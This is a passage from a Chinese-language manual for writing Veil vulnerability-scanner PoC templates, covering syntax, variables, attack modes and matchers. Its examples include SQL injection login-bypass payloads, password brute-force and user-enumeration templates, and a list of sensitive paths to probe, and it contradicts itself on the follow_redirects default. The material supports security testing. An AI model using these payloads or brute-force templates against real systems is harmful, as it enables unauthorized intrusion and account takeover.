# Veil PoC 编写完全手册

> 适用版本：Veil v1.2.1 | 文件扩展名：`.poc` | 编码：UTF-8

---

## 目录

1. [文件整体结构](#1-文件整体结构)
2. [行前缀速查表](#2-行前缀速查表)
3. [元数据（`## `）](#3-元数据)
4. [变量定义（`#$ `）](#4-变量定义)
   - 4.1 [单值变量](#41-单值变量)
   - 4.2 [多值变量（管道符分隔）](#42-多值变量管道符分隔)
   - 4.3 [文件加载变量（@file）](#43-文件加载变量file)
   - 4.4 [攻击模式（attack）](#44-攻击模式attack)
   - 4.5 [变量优先级与解析规则](#45-变量优先级与解析规则)
5. [HTTP 请求块](#5-http-请求块)
   - 5.1 [请求行](#51-请求行)
   - 5.2 [请求头](#52-请求头)
   - 5.3 [请求体 Body](#53-请求体-body)
   - 5.4 [请求级指令（`#@ `）](#54-请求级指令)
6. [匹配器（Matcher）完整参考](#6-匹配器matcher完整参考)
   - 6.1 [左值（LHS）完整列表](#61-左值lhs完整列表)
   - 6.2 [运算符完整列表](#62-运算符完整列表)
   - 6.3 [逻辑运算符与优先级](#63-逻辑运算符与优先级)
   - 6.4 [每个运算符详解](#64-每个运算符详解)
   - 6.5 [多条 Matcher 与 condition](#65-多条-matcher-与-condition)
7. [提取器（Extractor）完整参考](#7-提取器extractor完整参考)
   - 7.1 [提取来源（from）完整列表](#71-提取来源from完整列表)
   - 7.2 [提取方法完整列表](#72-提取方法完整列表)
   - 7.3 [提取器参数完整列表](#73-提取器参数完整列表)
   - 7.4 [各方法详解](#74-各方法详解)
8. [占位符与模板引擎](#8-占位符与模板引擎)
   - 8.1 [内置变量完整列表](#81-内置变量完整列表)
   - 8.2 [内置函数完整列表](#82-内置函数完整列表)
   - 8.3 [每个函数详解](#83-每个函数详解)
   - 8.4 [嵌套与迭代解析规则](#84-嵌套与迭代解析规则)
9. [多请求链式 PoC（`---`）](#9-多请求链式-poc)
    - 9.1 [链式执行规则（默认模式）](#91-链式执行规则默认模式)
    - 9.2 [首匹配停止模式（stop_scan）](#92-首匹配停止模式stop_scan)
10. [OOB 带外回调系统](#10-oob-带外回调系统)
    - 10.1 [工作原理](#101-工作原理)
    - 10.2 [Provider 优先级与自动选择](#102-provider-优先级与自动选择)
    - 10.3 [OOB 自动检测逻辑](#103-oob-自动检测逻辑)
    - 10.4 [在 PoC 中使用 OOB](#104-在-poc-中使用-oob)
    - 10.5 [OOB 占位符说明](#105-oob-占位符说明)
    - 10.6 [OOB 轮询参数](#106-oob-轮询参数内置不可在-poc-中修改)
    - 10.7 [完整 OOB 示例](#107-完整-oob-示例)
11. [注释规则](#11-注释规则)
12. [解析器行为与边界规则](#12-解析器行为与边界规则)
13. [完整综合示例](#14-完整综合示例)
14. [常见错误与正确写法对照表](#14-常见错误与正确写法对照表)

---

## 1. 文件整体结构

```
┌──────────────────────────────────────────────────────┐
│  ## id: CVE-2021-44228             ← 模板唯一 ID    │
│  ## name: Log4j2 RCE               ← 模板名称       │
│  ## author: hack007x               ← 作者           │
│  ## severity: critical             ← 严重级别       │
│  ## cve: CVE-2021-44228            ← CVE 编号       │
│  ## tags: log4j,rce,java           ← 标签           │
│  ## description: ...               ← 漏洞描述       │
│  ## affects: Apache Log4j 2.x      ← 影响范围       │
│  ## reference: https://...         ← 参考链接       │
│  ## cvss-score: 10.0               ← CVSS 评分      │
│  ## shodan-query: ...              ← Shodan 搜索语法 │
│  ## fofa-query: ...                ← FOFA 搜索语法   │
│  ## verification: true             ← 是否已验证      │
│                                                      │
│  #$ payload = "test"               ← 单值变量       │
│  #$ path = /a | /b | /c           ← 多值变量       │
│  #$ user = @file(users.txt)       ← 文件加载变量    │
│                                                      │
│  METHOD /path HTTP/1.1  ← HTTP 请求行（必须）        │
│  Header-Name: value     ← 请求头（可选）             │
│                         ← 空行（分隔头与体）         │
│  请求体内容             ← Body（可选）               │
│                                                      │
│  #@ attack: sniper      ← 攻击模式（可选）           │
│  #@ directive: value    ← 请求级指令                 │
│  #> extract: name=X,... ← 提取器                     │
│                                                      │
│  ---                    ← 多请求分隔符               │
│                                                      │
│  METHOD /path2 HTTP/1.1 ← 第二个请求块               │
│  ...                                                 │
└──────────────────────────────────────────────────────┘
```

**核心解析规则：**

- 文件内容按 `---`（独占一行，允许前后有空白字符）分割为多个**请求块（block）**
- 每个块内部按顺序经历四个状态：`Pre → Headers → Body → Directives`
- 状态一旦进入 Directives 就不会回退，Body 和 Headers 已关闭
- 全局的 `##` 和 `#$` 在任何状态下都可以出现，效果等同于写在文件顶部
- 文件编码统一为 UTF-8，行尾 `\r\n` 和 `\r` 会自动转为 `\n`

---

## 2. 行前缀速查表

| 前缀    | 必须有空格 | 作用                         | 可出现的位置     |
|---------|-----------|------------------------------|-----------------| 
| `## `   | ✅ 必须   | 元数据字段                    | 任意位置        |
| `#$ `   | ✅ 必须   | 变量定义                      | 任意位置        |
| `#@ `   | ✅ 必须   | 请求指令 / 匹配器 / 攻击模式   | 请求头区或指令区 |
| `#> `   | ✅ 必须   | 提取器                        | 请求头区或指令区 |
| `# `    | —         | 普通注释，整行被忽略           | 任意位置        |
| `#`     | —         | 空注释行，整行被忽略           | 任意位置        |
| `---`   | —         | 多请求块分隔符（独占一行）     | 块与块之间      |

> ⚠️ **前缀后面必须有一个空格。**
> `##name:` 会被解析器**静默忽略**（不报错，也不处理）。
> `#@matcher:` 同理。
> `@ condition: and`（漏掉 `#`）同样被**静默忽略**。
> 验证器（`-validate`）会检测这些错误并报告。

---

## 3. 元数据

格式：`## 字段名: 值`

元数据描述这个 PoC 的身份信息，同时可用于命令行 `-id`、`-severity`、`-tags`、`-cve` 参数过滤模板。

### 所有支持的元数据字段

| 字段名          | 类型       | 说明                                               | 是否必填          |
|----------------|------------|--------------------------------------------------|------------------|
| `id`           | 字符串     | 模板唯一标识符，用于 `-id` 过滤                     | ✅ **必填**       |
| `name`         | 字符串     | 模板显示名称；缺失时结果中显示文件路径              | ✅ **必填**       |
| `author`       | 字符串     | 模板作者                                           | ✅ **必填**       |
| `severity`     | 枚举       | 严重级别，见下方枚举值                             | ✅ **必填**       |
| `cve`          | 字符串     | CVE 编号，建议格式 `CVE-YYYY-NNNNN`               | 否               |
| `tags`         | 逗号列表   | 标签，多个用英文逗号分隔，可用 `-tags` 过滤        | 否               |
| `description`  | 字符串     | 漏洞描述，仅供阅读，不影响扫描逻辑                 | 否               |
| `affects`      | 字符串     | 受影响的软件及版本范围                             | 否               |
| `reference`    | 字符串     | 参考链接；可以写多行，每行一个 `## reference: URL` | 否               |
| `references`   | 字符串     | 同 `reference`，两者完全等效                       | 否               |
| `cvss-score`   | 浮点数     | CVSS 评分，范围 0.0 ~ 10.0                        | 否               |
| `shodan-query` | 字符串     | Shodan 搜索语法（仅供参考，不影响扫描）            | 否               |
| `fofa-query`   | 字符串     | FOFA 搜索语法（仅供参考，不影响扫描）              | 否               |
| `verification` | 枚举       | 是否已验证，值为 `true` 或 `false`                 | 否               |

> **必填字段说明：** `id`、`name`、`author`、`severity` 这四个字段是必填的。如果缺少任何一个，验证模式（`-validate`）会报 ERROR，扫描模式下该模板会被跳过并打印 `[SKIP]` 提示。

### `severity` 的合法枚举值

| 值         | 含义     | 终端颜色 |
|----------|----------|--------|
| `critical` | 严重     | 红色    |
| `high`     | 高危     | 黄色    |
| `medium`   | 中危     | 蓝色    |
| `low`      | 低危     | 青色    |
| `info`     | 信息     | 绿色    |

> 解析器对 severity 执行 `strings.ToLower(val)`，所以写 `High` 也能被解析，但推荐统一小写。

### 完整元数据示例

```poc
## id: CVE-2000-0760

## name: Jakarta Tomcat 3.1 and 3.0 - Information Disclosure
## author: hack007x
## severity: medium
## cve: CVE-2000-0760
## tags: cve,cve2000,jakarta,tomcat,exposure
## description: Jakarta Tomcat 3.1 and 3.0 under Apache contain a vulnerability in the Snoop servlet that reveals sensitive system information when a remote attacker requests a nonexistent URL with a .snp extension.
## affects: Apache Tomcat 3.0, 3.1
## reference: https://www.exploit-db.com/exploits/20132
## reference: https://nvd.nist.gov/vuln/detail/CVE-2000-0760
## cvss-score: 6.4
## shodan-query: cpe:"cpe:2.3:a:apache:tomcat"
## fofa-query: body="apache tomcat" | body="jk status manager"
## verification: true
```

---

## 4. 变量定义

格式：`#$ 变量名 = 值`

变量系统支持三种定义方式：单值变量、多值变量（管道符分隔）、文件加载变量。

### 4.1 单值变量

最基本的变量定义方式，一个变量名对应一个固定值。

**格式：**

```
#$ 变量名 = 值
#$ 变量名 = "值"
#$ 变量名 = '值'
```

**规则：**

- 变量名必须是合法标识符：以字母或下划线开头，后跟字母、数字、下划线（正则：`[A-Za-z_][A-Za-z0-9_]*`）
- 值可以用双引号 `"..."` 或单引号 `'...'` 包裹，也可以不加引号
- 引号剥离：只剥除**首尾**配对的引号：
  - `"value"` → `value`
  - `'value'` → `value`
  - `"value with 'single'"` → `value with 'single'`（外层双引号被剥，内部单引号保留）
  - `value without quotes` → `value without quotes`
- 值中可以包含 `{{其他变量}}` 占位符（在运行时解析，不是在定义时解析）
- 可在请求路径、请求头、请求体中通过 `{{变量名}}` 引用
- 变量名**区分大小写**（查找时先精确匹配，再进行大小写不敏感的回退匹配）
- 定义在 `#$` 中的变量**优先级低于**提取器提取到的同名变量（提取器的值会覆盖）
- `#$` 可以出现在文件的任何位置（Pre、Headers、Body、Directives 区均可）

**示例：**

```poc
#$ path = /api/v1/users
#$ payload = "admin' OR '1'='1"
#$ token = Bearer_test123
#$ marker = {{random_str(12)}}
```

引用：

```poc
GET {{path}}?id={{payload}} HTTP/1.1
Authorization: {{token}}
```

### 4.2 多值变量（管道符分隔）

当一个变量需要尝试多个不同的值时，使用 `|`（管道符）分隔多个值。运行时会根据**攻击模式**对每个值逐一尝试。

**格式：**

```
#$ 变量名 = 值1 | 值2 | 值3
```

**规则：**

- 管道符 `|` 前后的空白字符会被自动去除
- 每个值可以单独加引号，也可以不加
- 值不能为空（空值会被自动过滤）
- 如果只有一个非空值，会退化为普通单值变量
- 多值变量的第一个值作为默认值，兼容单值引用场景
- 运行时引擎会自动遍历所有值，**任一值命中即判定漏洞存在**

**典型场景：** 一个漏洞有多个可能的利用路径，需要逐一尝试。

**示例 1：多路径探测**

```poc
## id: wp-user-enum-001
## name: WordPress 用户枚举
## author: hack007x
## severity: medium
## tags: wordpress,enum

#$ search_path = /wp-json/wp/v2/users?search=@ | /?rest_route=/wp/v2/users&search=@

GET {{search_path}} HTTP/1.1
Host: {{Hostname}}
Accept: application/json

#@ matcher: status_code == 200
#@ matcher: body contains '"id"'
```

> 上面的 PoC 运行时会自动发送两个请求：
> 1. `GET /wp-json/wp/v2/users?search=@`
> 2. `GET /?rest_route=/wp/v2/users&search=@`
>
> 任何一个返回符合条件的响应，即判定漏洞存在。不需要写两个请求块或两个变量。

**示例 2：多 Payload 测试**

```poc
#$ sqli_payload = "' OR '1'='1" | "' OR 1=1--" | "admin'--" | "1' UNION SELECT NULL--"

POST /login HTTP/1.1
Host: {{Hostname}}
Content-Type: application/x-www-form-urlencoded

username=admin&password={{sqli_payload}}

#@ matcher: status_code == 200
#@ matcher: body contains "Welcome"
```

**示例 3：多端口/多路径组合**

```poc
#$ admin_path = /admin | /manager | /console | /admin.php | /wp-admin

GET {{admin_path}} HTTP/1.1
Host: {{Hostname}}

#@ matcher: status_code == 200
#@ matcher: body not_contains "404"
```

### 4.3 文件加载变量（@file）

当需要从外部文件加载大量值时（如用户名字典、密码字典），使用 `@file()` 语法从文本文件中读取。

**格式：**

```
#$ 变量名 = @file(文件路径)
#$ 变量名 = @file("文件路径")
#$ 变量名 = @file('文件路径')
```

**规则：**

- 文件路径可以是绝对路径或相对路径
- 相对路径基于 **PoC 模板文件所在目录**进行解析
- 文件中每行一个值，自动去除首尾空白
- 空行和以 `#` 开头的注释行会被自动跳过
- 文件不存在或无法读取时，变量值列表为空（不会报错中断）
- 加载后行为与多值变量完全一致（根据攻击模式遍历）
- 第一行的值作为默认值

**字典文件格式（例如 `usernames.txt`）：**

```
# 常用管理员用户名
admin
administrator
root
test
guest
manager
```

**示例 1：用户名枚举**

```poc
## id: user-enum-001
## name: 用户名枚举
## author: hack007x
## severity: low
## tags: enum,brute

#$ username = @file(dicts/usernames.txt)

GET /api/user/check?name={{username}} HTTP/1.1
Host: {{Hostname}}

#@ matcher: status_code == 200
#@ matcher: body contains '"exists":true'
#> extract: name=found_user, from=body, regex=/"username"\s*:\s*"([^"]+)"/, group=1
```

**示例 2：弱口令爆破（配合攻击模式）**

```poc
## id: weak-auth-001
## name: 弱口令爆破
## author: hack007x
## severity: high
## tags: brute,auth

#$ username = @file(dicts/usernames.txt)
#$ password = @file(dicts/passwords.txt)

POST /api/login HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json

{"username":"{{username}}","password":"{{password}}"}

#@ attack: clusterbomb
#@ matcher: status_code == 200
#@ matcher: body contains '"token"'
#> extract: name=login_user, from=body, json=$.data.username
#> extract: name=login_token, from=body, json=$.data.token
```

**示例 3：目录字典文件**

文件 `dicts/paths.txt`：

```
# 敏感路径字典
/actuator/env
/actuator/heapdump
/.env
/config.php.bak
/wp-config.php.bak
/server-status
/.git/config
/swagger-ui.html
/api-docs
/graphql
```

```poc
## id: sensitive-path-001
## name: 敏感路径扫描
## author: hack007x
## severity: medium

#$ path = @file(dicts/paths.txt)

GET {{path}} HTTP/1.1
Host: {{Hostname}}

#@ matcher: status_code == 200
#@ matcher: body not_contains "404"
#@ matcher: body not_contains "Not Found"
```

### 4.4 攻击模式（attack）

当模板中存在**多个多值变量**时，攻击模式决定它们如何组合。通过 `#@ attack:` 指令设置。

**格式：**

```
#@ attack: sniper
#@ attack: pitchfork
#@ attack: clusterbomb
```

#### 三种攻击模式详解

| 模式          | 说明                     | 请求数量                                  | 适用场景             |
|-------------|------------------------|-----------------------------------------|--------------------| 
| `sniper`    | 逐个变量迭代，其余保持默认值 | 各变量值总数之和（去重后）                | 单变量多路径枚举     |
| `pitchfork` | 所有变量同步步进（zip）    | 最短变量列表的长度                         | 用户名-密码配对      |
| `clusterbomb` | 笛卡尔积全组合          | 各变量值数量的乘积（上限 10,000）          | 弱口令爆破          |

#### `sniper`（狙击手模式，默认）

每次只迭代一个变量，其他变量保持第一个值不变。轮流对每个变量进行迭代。

```
变量 A = [a1, a2]
变量 B = [b1, b2, b3]

生成的组合：
(a1, b1)  ← A 的第一轮
(a2, b1)  ← A 的第二轮
(a1, b1)  ← B 的第一轮（A 回到默认）—— 会被去重跳过
(a1, b2)  ← B 的第二轮
(a1, b3)  ← B 的第三轮

实际请求数（去重后）：4 次
```

**适用场景：** 多条路径分别尝试，且变量之间独立无关。

**示例：**

```poc
#$ api_path = /api/v1 | /api/v2 | /api
#$ format = json | xml

GET {{api_path}}/users.{{format}} HTTP/1.1
Host: {{Hostname}}

#@ attack: sniper
#@ matcher: status_code == 200
```

#### `pitchfork`（叉子模式）

所有变量同步步进，类似 `zip` 操作。第 1 个请求用所有变量的第 1 个值，第 2 个请求用所有变量的第 2 个值，以此类推。

```
变量 A = [admin, root, test]
变量 B = [admin123, toor, test123]

生成的组合：
(admin, admin123)
(root, toor)
(test, test123)

请求数：3 次（= 最短列表长度）
```

**适用场景：** 用户名和密码一一对应的已知凭据列表。

**示例：**

```poc
#$ username = admin | root | test
#$ password = admin123 | toor | test123

POST /login HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json

{"user":"{{username}}","pass":"{{password}}"}

#@ attack: pitchfork
#@ matcher: status_code == 200
#@ matcher: body contains "success"
```

也可以结合文件使用：

文件 `dicts/creds_user.txt`：
```
admin
root
test
```

文件 `dicts/creds_pass.txt`：
```
admin123
toor
test123
```

```poc
#$ username = @file(dicts/creds_user.txt)
#$ password = @file(dicts/creds_pass.txt)

POST /login HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json

{"user":"{{username}}","pass":"{{password}}"}

#@ attack: pitchfork
#@ matcher: status_code == 200
#@ matcher: body contains "token"
```

#### `clusterbomb`（集束炸弹模式）

对所有变量的值进行**笛卡尔积**全组合，穷举每一种可能。

```
变量 A = [admin, root]
变量 B = [123, 456, 789]

生成的组合：
(admin, 123)
(admin, 456)
(admin, 789)
(root, 123)
(root, 456)
(root, 789)

请求数：6 次（= 2 × 3）
```

> ⚠️ **安全限制：** 笛卡尔积组合数上限为 **10,000 次**，超过此限制后多余的组合会被截断。注意控制字典大小，避免产生过多请求。

**适用场景：** 未知用户名和密码的弱口令爆破。

**示例：**

```poc
#$ username = admin | root | test | guest
#$ password = 123456 | admin | password | admin123 | root

POST /api/auth HTTP/1.1
Host: {{Hostname}}
Content-Type: application/x-www-form-urlencoded

username={{username}}&password={{password}}

#@ attack: clusterbomb
#@ matcher: status_code == 200
#@ matcher: body not_contains "error"
#@ matcher: body contains "token"
```

#### 攻击模式与单值变量的关系

- **只有多值变量参与迭代**，普通单值变量不受攻击模式影响
- 如果模板中没有任何多值变量，攻击模式设置无效（正常执行一次）
- 如果只有一个多值变量，三种模式效果相同（逐个值尝试）
- 攻击模式影响的是整个模板（全局设置），不是单个请求块

#### 攻击模式速查决策

```
只有 1 个多值变量？   → 用 sniper（默认即可）
多变量一一对应？     → 用 pitchfork
多变量穷举组合？     → 用 clusterbomb
```

### 4.5 变量优先级与解析规则

变量在运行时按以下优先级解析（从高到低）：

| 优先级 | 来源                  | 说明                                           |
|-------|-----------------------|----------------------------------------------|
| 1（最高）| 提取器提取的变量       | 前一个请求的 `#> extract:` 提取到的值           |
| 2     | 多值变量当前迭代值      | `#$` 定义的多值变量在当前迭代轮次中的值         |
| 3     | 单值变量               | `#$` 定义的普通变量值                          |
| 4     | 内置 URL 变量          | `{{Hostname}}`、`{{BaseURL}}` 等              |
| 5（最低）| 内置动态变量           | `{{random_ua}}`、`{{timestamp}}` 等           |

> **多值变量的默认值：** 多值变量的第一个值同时存储在单值变量表中，保证在不需要迭代的上下文中也能引用。

---

## 5. HTTP 请求块

### 5.1 请求行

格式：`METHOD /path` 或 `METHOD /path HTTP/1.1`（HTTP 版本号部分被解析器忽略，仅取前两个字段）

**HTTP 方法必须全大写**。支持的全部方法（9 种）：

| 方法        | 说明                   |
|-----------|----------------------|
| `GET`     | 获取资源               |
| `POST`    | 提交数据               |
| `PUT`     | 更新资源               |
| `DELETE`  | 删除资源               |
| `PATCH`   | 部分更新               |
| `HEAD`    | 只获取响应头            |
| `OPTIONS` | 查询服务器支持的方法     |
| `TRACE`   | 回显请求（调试）        |
| `CONNECT` | 建立隧道               |

> 方法名必须是上表中的精确大写形式。`get`、`Get`、`gET` 均不被识别，解析器会忽略该行（验证器会报 ERROR）。

**路径规则：**

- 相对路径（如 `/admin/users`）：自动拼接到目标 URL 的 `scheme://host` 后面，路径前缀 `/` 会被规范化
- 绝对 URL（如 `https://other.com/api`）：直接使用，完全忽略目标 URL
- 路径中可使用任意 `{{变量}}` 占位符

```poc
GET /actuator/env HTTP/1.1

POST /api/login HTTP/1.1

DELETE https://{{Hostname}}/api/user/1 HTTP/1.1
```

### 5.2 请求头

紧跟请求行之后，格式为 `Header-Name: 值`，每行一个。

- Header 名和值都支持 `{{变量}}` 占位符
- 解析方式：以第一个 `:` 为分隔符，`:` 左边为 Header 名，右边为值
- 遇到**空行**时：解析器从 Headers 状态转入 Body 状态
- 遇到 `#@ ` 或 `#> ` 时：直接转入 Directives 状态（跳过 Body）
- 同名 Header 会被后出现的值覆盖（Go map 语义）

```poc
GET /admin HTTP/1.1
Host: {{Hostname}}
User-Agent: {{random_ua}}
Accept: application/json, text/html
Content-Type: application/x-www-form-urlencoded
Authorization: Bearer {{token}}
X-Forwarded-For: 127.0.0.1
X-Custom-Header: {{base64(admin:password)}}
Cookie: session={{session_id}}
```

### 5.3 请求体 Body

请求头与 Body 之间必须有**一个空行**。Body 内容直到遇到第一个 `#@ ` 或 `#> ` 行为止。

- Body 支持任意文本格式：JSON、XML、表单数据、原始文本等
- Body 中支持 `{{变量}}` 占位符
- 最终 Body 会经过 `strings.TrimSpace` 处理（去除首尾空白）
- Body 中的空行会作为内容保留

```poc
POST /api/login HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json

{"username":"{{user}}","password":"{{pass}}","remember":true}

#@ matcher: status_code == 200
```

```poc
POST /upload HTTP/1.1
Host: {{Hostname}}
Content-Type: application/x-www-form-urlencoded

username=admin&password={{url_encode(p@ss!word)}}&action=login
```

### 5.4 请求级指令

每个 `#@ ` 行指定一条指令，作用于**当前请求块**。

#### 全部支持的指令键

| 指令键              | 值类型         | 默认值    | 说明                                               |
|-------------------|--------------|---------|--------------------------------------------------|
| `matcher`         | 表达式字符串   | 无      | 添加一条匹配规则（详见第 6 节）                    |
| `condition`       | `and` / `or`  | `and`   | 控制多条 matcher 之间的逻辑关系                   |
| `follow_redirects`| 布尔值         | `true`  | 是否跟随 HTTP 重定向（默认不跟随，需要时显式声明）                              |
| `timeout`         | 整数（秒）     | `10`    | 本请求的超时时间，覆盖全局 `-timeout`             |
| `oob`             | `dns`/`http`  | 无      | 声明期望的 OOB 带外回调类型                       |
| `attack`          | 攻击模式枚举   | `sniper`| **模板级**。多值变量的组合方式（详见第 4.4 节）     |
| `stop_scan`       | 布尔值         | `false` | **模板级**。设为 `true` 时，多请求块中任一匹配即判定漏洞，立即停止不再发送剩余请求（详见第 9.2 节）


> 指令键名会被转为小写后匹配，所以 `Matcher` 和 `MATCHER` 等同于 `matcher`。

#### `follow_redirects` 的值解析

默认值为 **false**（不跟随重定向）。如果需要跟随重定向，必须显式声明 `#@ follow_redirects: true`。
只有这三个值为 **true**：`true`、`1`、`yes`。
其余任何值（包括 `false`、`0`、`no` 乃至拼写错误）均为 **false**。
> 💡 **设计理由：** 大多数 PoC 验证需要精确匹配服务端响应（如检测 302 跳转本身是漏洞特征），自动跟随重定向反而会掩盖真实行为。因此默认不跟随，需要时才显式开启。

#### `timeout` 的值解析

必须是能被 `strconv.Atoi` 解析的纯整数字符串。非整数值（如 `10s`、`abc`）会**静默忽略**，保持默认值 10 秒。

> 在 runner 内部，timeout 通过 `context.WithTimeout` 在每次请求时动态应用，确保每个请求的超时都是独立的。

#### `oob` 的合法值

| 值      | 说明                         |
|--------|------------------------------|
| `dns`  | 期望触发 DNS 查询回调         |
| `http` | 期望触发 HTTP 请求回调        |

#### `attack` 的合法值

| 值              | 说明                                   |
|----------------|--------------------------------------|
| `sniper`       | 逐个变量迭代，其余保持默认值（默认）     |
| `pitchfork`    | 所有变量同步步进（zip 模式）            |
| `clusterbomb`  | 笛卡尔积穷举所有组合                   |

> `attack` 是模板级设置，虽然写在 `#@ ` 指令中，但影响整个模板的变量迭代行为，不是仅影响当前请求块。

#### 未知指令键的行为

如 `#@ unknown_key: val`，解析器 switch-case 无匹配，**静默丢弃**，不报错。验证器会检测并报 ERROR。

#### 示例

```poc
GET /slow-api HTTP/1.1
Host: {{Hostname}}

#@ timeout: 30
#@ follow_redirects: true
#@ attack: clusterbomb
#@ condition: or
#@ matcher: status_code == 200
#@ matcher: status_code == 302
#@ oob: dns
#@ matcher: oob_received == true
```

---

## 6. 匹配器（Matcher）完整参考

格式：`#@ matcher: 表达式`

匹配器用于判断 HTTP 响应是否符合漏洞特征。**只有所有请求块的所有匹配器全部通过，才最终判定为漏洞存在。** 任何一个请求块的匹配器不通过，扫描立即终止，该模板判定为不匹配。

### 6.1 左值（LHS）完整列表

左值代表从 HTTP 响应中取出哪一部分进行比较。

| 左值写法                          | 说明                                                     | 数据类型 |
|----------------------------------|--------------------------------------------------------|--------|
| `status_code`                    | HTTP 响应状态码，如 `200`、`404`                         | 整数    |
| `status`                         | 同 `status_code`，两者完全等效                           | 整数    |
| `body`                           | 完整的响应体文本                                         | 字符串  |
| `url`                            | 最终响应的 URL（跟随重定向后的实际 URL）                  | 字符串  |
| `oob_received`                   | 是否收到 OOB 带外回调，值为布尔型                         | 布尔值  |
| `response_time`                  | 本次请求的响应延迟（秒，浮点数），用于盲注/延迟注入检测     | 浮点数  |
| `content_length`                 | 响应体字节长度（`len(body)`）                            | 整数    |
| `body_length`                    | 同 `content_length`，两者完全等效                        | 整数    |
| `header["Header-Name"]`          | 指定响应头的值，Header 名**不区分大小写**                 | 字符串  |
| `header['Header-Name']`          | 同上，支持单引号                                         | 字符串  |
| `headers["Header-Name"]`         | 同上，`header` 和 `headers` 等效                        | 字符串  |
| `headers.header-name`            | 点号语法，Header 名会被转为小写后查找                     | 字符串  |
| `header.header-name`             | 同上                                                     | 字符串  |
| _提取器变量名_                    | 通过 `#> extract:` 提取到的变量可直接作为左值引用          | 字符串  |

> **注意：** 响应头的 Key 在内部统一转为小写后再做比较，因此 `header["Content-Type"]` 和 `header["content-type"]` 等效。

> **提取器变量作为左值：** 在同一请求或前序请求中通过 `#> extract:` 提取到的变量名（如 `version`、`db_version`），可以直接在 `#@ matcher:` 中作为左值使用。查找规则：先区分大小写精确匹配，再不区分大小写回退匹配。详见下方 [6.4 节示例](#提取器变量作为左值)。

### 6.2 运算符完整列表

运算符按照解析器的匹配优先级排列（从最先匹配到最后匹配）：

| 运算符          | 匹配优先级 | 适用类型     | 区分大小写 | 说明                                               |
|---------------|----------|------------|----------|----------------------------------------------------| 
| `not_contains`| 1（最先） | 字符串       | ❌ 否    | 左值不包含右值子串                                  |
| `starts_with` | 2        | 字符串       | ✅ 是    | 左值以右值开头                                      |
| `ends_with`   | 3        | 字符串       | ✅ 是    | 左值以右值结尾                                      |
| `version_le`  | 4        | 版本字符串   | —        | 语义化版本比较：左值 ≤ 右值                         |
| `version_ge`  | 5        | 版本字符串   | —        | 语义化版本比较：左值 ≥ 右值                         |
| `version_lt`  | 6        | 版本字符串   | —        | 语义化版本比较：左值 < 右值                         |
| `version_gt`  | 7        | 版本字符串   | —        | 语义化版本比较：左值 > 右值                         |
| `version_eq`  | 8        | 版本字符串   | —        | 语义化版本比较：左值 == 右值                        |
| `version_ne`  | 9        | 版本字符串   | —        | 语义化版本比较：左值 != 右值                        |
| `contains`    | 10       | 字符串       | ❌ 否    | 左值包含右值子串                                    |
| `matches`     | 11       | 字符串       | ❌ 否    | 左值匹配正则表达式                                  |
| `==`          | 12       | 整数/浮点/字符串/布尔 | ✅ 是 | 完全相等                                   |
| `!=`          | 13       | 整数/浮点/字符串/布尔 | ✅ 是 | 不等于                                     |
| `<=`          | 14       | 整数/浮点/版本† | —     | 小于等于                                           |
| `>=`          | 15       | 整数/浮点/版本† | —     | 大于等于                                           |
| `<`           | 16       | 整数/浮点/版本† | —     | 小于                                               |
| `>`           | 17（最后）| 整数/浮点/版本† | —     | 大于                                               |

> **版本†：** 标准比较运算符 `<`、`>`、`<=`、`>=` 会自动检测两侧是否为版本号格式（形如 `X.Y.Z`），若是则执行语义化版本比较而非字典序比较。因此 `version < "1.1.8"` 和 `version version_lt "1.1.8"` 效果相同。显式的 `version_*` 运算符语义更明确，推荐在版本比较场景中使用。
>
> **运算符匹配优先级说明：** 解析器从长到短尝试匹配运算符。`not_contains` 先于 `contains` 匹配，`version_le` 先于 `version_lt` 匹配，避免前缀误拆。`<=` 和 `>=` 先于 `<` 和 `>` 匹配。
>
> **文字运算符**（`not_contains`、`starts_with`、`ends_with`、`contains`、`matches`、`version_*`）必须前后有空白字符。
> **符号运算符**（`==`、`!=`、`<=`、`>=`、`<`、`>`）前后允许有空白也允许没有。

### 6.3 逻辑运算符与优先级

| 运算符      | 优先级（从高到低） | 说明                             |
|-----------|--------------|--------------------------------|
| `(...)` 括号 | 最高         | 强制提升括号内表达式的优先级      |
| `not ` 前缀 | 高           | 单词形式的 NOT，后跟空格          |
| `!` 前缀   | 高           | 符号形式的 NOT（不能用于 `!=`）   |
| `&&`      | 中           | 与（AND），两边都为 true 才为 true |
| `\|\|`    | 低           | 或（OR），任意一边为 true 就为 true |

**求值顺序：**

1. 先分割 `||`（最低优先级）
2. 再分割 `&&`
3. 最后处理 `not`/`!` 前缀和括号
4. 括号、引号内的字符串以及正则 `/pattern/` 内的 `||` / `&&` 不会被当作逻辑运算符分割

### 6.4 每个运算符详解

#### `==`（等于）

- **对整数**：直接数值比较
- **对字符串**：区分大小写的完全匹配
- **对布尔值**（`oob_received`）：与 `true` 或 `false` 比较

```poc
#@ matcher: status_code == 200
#@ matcher: body == "OK"
#@ matcher: oob_received == true
#@ matcher: header["server"] == "nginx"
```

#### `!=`（不等于）

与 `==` 逻辑相反，支持相同的数据类型。

```poc
#@ matcher: status_code != 404
#@ matcher: body != ""
#@ matcher: oob_received != false
```

#### `<`、`>`、`<=`、`>=`（数值 / 浮点 / 版本比较）

支持三种数据类型，按优先级自动判定：

1. **整数比较**：当 LHS 为整数类型（`status_code`、`content_length`）且 RHS 能被 `strconv.Atoi` 转换为整数时
2. **浮点比较**：当 LHS 为浮点类型（`response_time`）且 RHS 能被 `strconv.ParseFloat` 转换时
3. **版本比较**：当 LHS 和 RHS 都符合版本号格式（形如 `X.Y.Z`）时，自动执行语义化版本比较
4. **字符串回退**：以上均不满足时，进行字典序字符串比较

```poc
# 整数比较（status_code）
#@ matcher: status_code >= 200
#@ matcher: status_code < 300
#@ matcher: status_code >= 200 && status_code <= 299

# 整数比较（content_length）
#@ matcher: content_length > 0
#@ matcher: content_length > 1024

# 浮点比较（response_time，单位：秒）
#@ matcher: response_time > 10
#@ matcher: response_time >= 5.5

# 版本自动比较（LHS 和 RHS 都是版本号格式时自动生效）
#@ matcher: version < "1.1.8"
```

#### `response_time`（响应延迟）

`response_time` 是浮点数类型（float64），表示本次 HTTP 请求从发出到收到完整响应的耗时（秒）。典型场景：SQL 盲注延迟注入、命令盲注 `sleep` 验证。

```poc
# 基本用法：响应超过 10 秒，判定为延迟注入成功
#@ matcher: response_time > 10

# 配合其他条件组合
